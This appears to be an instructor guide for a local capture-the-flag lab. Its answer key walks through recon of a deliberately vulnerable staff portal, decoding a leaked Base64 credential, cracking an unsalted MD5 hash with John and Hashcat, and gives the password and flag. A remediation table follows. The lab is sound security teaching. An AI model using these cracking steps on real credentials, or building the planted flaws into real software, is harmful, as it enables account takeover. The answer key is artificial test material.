# Riverside Staff Portal — Ethical Hacking Lab (Instructor Guide)

**Level:** Intermediate
**Skills practiced:** reconnaissance (robots.txt, JS source review), API/endpoint discovery,
encoding (Base64) recognition, offline hash cracking, responsible disclosure write-up.

> ⚠️ Run this only on an isolated machine or local network you control (e.g. `localhost`
> or an internal lab VM). Never expose it to the public internet.

---

## 1. Setup

```bash
mkdir riverside-lab && cd riverside-lab
# copy server.js and the public/ folder in
npm install express
node server.js
```

Visit `http://localhost:3000`.

---

## 2. Attack Chain (what students are meant to discover)

```
[ Homepage ]
     │
     ├──► 1. Check /robots.txt ─────────────► Reveals /staff-portal/ and /_backup/
     │
     ├──► 2. View page source / site.js ────► Finds dev comment: /_backup/export?mode=debug
     │
     ├──► 3. Request /_backup/export?mode=debug ─► Gets Base64 blob + response header hint
     │
     ├──► 4. Decode Base64 ──────────────────► Reveals username + MD5 hash
     │
     └──► 5. Crack hash (John/Hashcat + rockyou.txt) ──► Recovers password ──► Logs in ──► Flag
```

## 3. Embedded Hints Matrix

| Location | Hint Type | Clue Provided | Student Action |
|---|---|---|---|
| `/robots.txt` | Recon | Disallowed paths `/staff-portal/`, `/_backup/` | Realize "disallowed" paths are worth checking manually |
| `public/js/site.js` | Code recon | Comment naming the real backup endpoint | Discover `/_backup/export?mode=debug` |
| `X-Backup-Notice` response header | Cracking hint | "dictionary-based passwords (rockyou.txt)" | Know which wordlist to use |
| `/_backup/export` JSON (after decoding) | Hash ID | `"hash_algo": "md5"` | Pick correct hashcat/john mode |

---

## 4. Student Solution Walkthrough (for your answer key)

**Step 1 — Recon**
```
curl http://localhost:3000/robots.txt
```
Shows `Disallow: /staff-portal/` and `Disallow: /_backup/` — a strong signal to explore both.

**Step 2 — Inspect client-side code**
Open DevTools → Sources (or `curl http://localhost:3000/js/site.js`). Finds:
```
// DEV NOTE (remove before launch): backup export still live at
// /_backup/export?mode=debug
```

**Step 3 — Hit the leaky endpoint**
```
curl -i "http://localhost:3000/_backup/export?mode=debug"
```
Returns a Base64 string, plus response header:
```
X-Backup-Notice: Legacy accounts use dictionary-based passwords (see rockyou.txt).
```

**Step 4 — Decode it**
```bash
echo "<base64 string>" | base64 -d
```
Reveals JSON:
```json
{"account":"r_admin","password_hash":"d5c0607301ad5d5c1528962a83992ac8","hash_algo":"md5", ...}
```

**Step 5 — Crack the hash**
```bash
echo "d5c0607301ad5d5c1528962a83992ac8" > hash.txt

# John the Ripper
john --format=raw-md5 --wordlist=rockyou.txt hash.txt

# or Hashcat
hashcat -m 0 -a 0 hash.txt rockyou.txt
```
Password recovered: **`sunshine1`**

**Step 6 — Log in**
Go to `/staff-portal`, enter `r_admin` / `sunshine1` → flag displayed:
`FLAG{r1v3rs1d3_b4ckup_l34k_2026}`

---

## 5. Student Deliverable: Remediation Report Template

Have each student fill this in as their write-up.

| # | Vulnerability Found | Impact | Recommended Fix |
|---|---|---|---|
| 1 | `robots.txt` / JS comments disclose internal paths and debug endpoints | Attackers learn hidden routes without any scanning | Strip dev comments in CI/CD build step; don't rely on robots.txt or obscurity for access control |
| 2 | Unauthenticated `/_backup/export` endpoint | Leaks credentials to anyone who finds the URL | Require authentication + IP allowlisting on any internal/admin API; remove debug endpoints before deploy |
| 3 | Password hashed with unsalted MD5 | MD5 is fast and unsalted, making offline cracking with wordlists (e.g. rockyou.txt) trivial | Use a slow, salted algorithm — bcrypt, scrypt, or Argon2id — with a per-user salt and adequate work factor |
| 4 | Weak, dictionary-based password (`sunshine1`) | Even a properly hashed password is crackable if it's a common word/pattern | Enforce a password policy (min. length 14–16, block top-10k breached passwords, encourage passphrases) |
| 5 | (Optional bonus) No rate limiting on `/staff-portal/login` | Allows unlimited online brute-force attempts | Add login attempt throttling / account lockout / CAPTCHA after repeated failures |

---

## 6. Ideas to Extend the Lab Later
- Add a second, harder path (e.g. a JWT with a weak signing secret) for advanced students.
- Add basic rate-limiting so students also have to reason about *online* vs *offline* attacks.
- Turn the remediation table into an actual pull request students submit against a "fixed" branch of the app.
